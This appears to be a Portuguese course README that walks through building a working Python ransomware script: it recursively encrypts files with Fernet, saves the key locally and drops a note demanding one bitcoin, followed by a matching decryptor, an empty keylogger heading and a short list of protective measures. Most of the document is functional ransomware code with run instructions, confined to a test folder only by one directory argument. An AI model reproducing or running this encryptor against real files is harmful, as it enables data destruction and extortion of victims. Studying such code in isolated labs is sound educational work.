# CiberSant-Dio-Ranso+Key

CRIANDO UM MALWARE DE CRIPTOGRAFIA

1 - Usando VsCode para criar o ambiente de desevolvimento.
1.1 - Crie um pasta e a nomeie como malware.
1.2 - Clique com botao direito nela e abra com o vscode.
1.3 - Dentro da pasta raiz, crie uma sub-pasta com nome test_files.
1.4 - Dentro dessa sub-pasta, crie dois aquivos com os seguintes conteudos:

a) - data_secret.txt

area51 senha roswell
comprovante de pagamento - adelio bispo
senha conta alexandre de morais - 1234@
Acesso aos dados secretos!

b) - password.txt

Senha1: DIO_2026@hackers!@#

1.5 - Abra o terminal do projeto e instale o seguinte pacote de criptografia do Python, digitando:

pip install cryptography

1.6 - Dentro da pasta raiz, crie um aquivo chamado ransoware.py, com o seguinte codigo:
Obs:Esse arquivo sera o responsavel por realizar a criptografia.

from cryptography.fernet import Fernet 
import os

#1. Gerar uma chave de criptografia e salvar.
def gerar_chave():
    chave = Fernet.generate_key() 
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

#3. Criptografar um unico arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_encriptados = f.encrypt(dados)
        with open(arquivo, "wb") as file:
            file.write(dados_encriptados)

#4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

#5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("leia isso.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 bitcoin e comprovante, para endereço X\n")
        f.write("Depois do pagamento, enviaremos a chave para vc descriptografar seus dados\n")

#6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Aquivos Criptografados!") 

if __name__=="__main__":
    main()   


1.7 - Crie tambem na pasta raiz o arquivo leia_isso.txt, com o sequinte conteudo:

Seus arquivos foram criptografados!
Envie 1 bitcoin e comprovante, para endereco X
Depois do pagamento, enviaremos a chave para vc descriptografar seus dados

1.8 - No terminal, rode o seguinte comando:

py .\ransoware.py

Obs:Verifique que dentro do projeto uma cheve criptografica foi criada, e que seus arquivos secretos agora estao criptografados.

1.9 - Agora para descriptografar os dados, crie na pasta raiz o arquivo descriptografar.py, com o seguinte conteudo:

from cryptography.fernet import Fernet
import os

#1. descriptografar
def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

#2. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista 

#3. Execução principal
def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Aquivos descriptografados! Seus arquivos foram restaurados") 

if __name__=="__main__":
    main()        

1.10 - Agora rode no terminal o comando:

py .\descriptografar.py

Obs:E verifique que seus arquivos foram restaurados.

=======================================================================

CRIANDO UM KEYLOGGER DE CAPTURA DO TECLADO






=======================================================================

Como se proteger:

1 - Manter sempre os sistemas, apps e dispositivos de redes atualizados.
2 -Ter um bom antivirus(Anti Malware + Anti Pishing).
3 - Sistemas de prevenção de intrusões (IPS), soluções de detecção e resposta (EDR/NDR) e firewalls de próxima geração (NGFW).
4 - Fazer sempre Backups dos arquivos(Se possivel manter ao menos 1 em local isolado e seguro).
5 - Treinamento e consientização constante das equipes e usuarios, afim de torna-los menos sucetiveis a ataques de engenharia social.
6 - No caso dos estudantes e profissionais de segurança da informação, utilizar sempre nos testes e estudos, ambientes isoladose controlados.
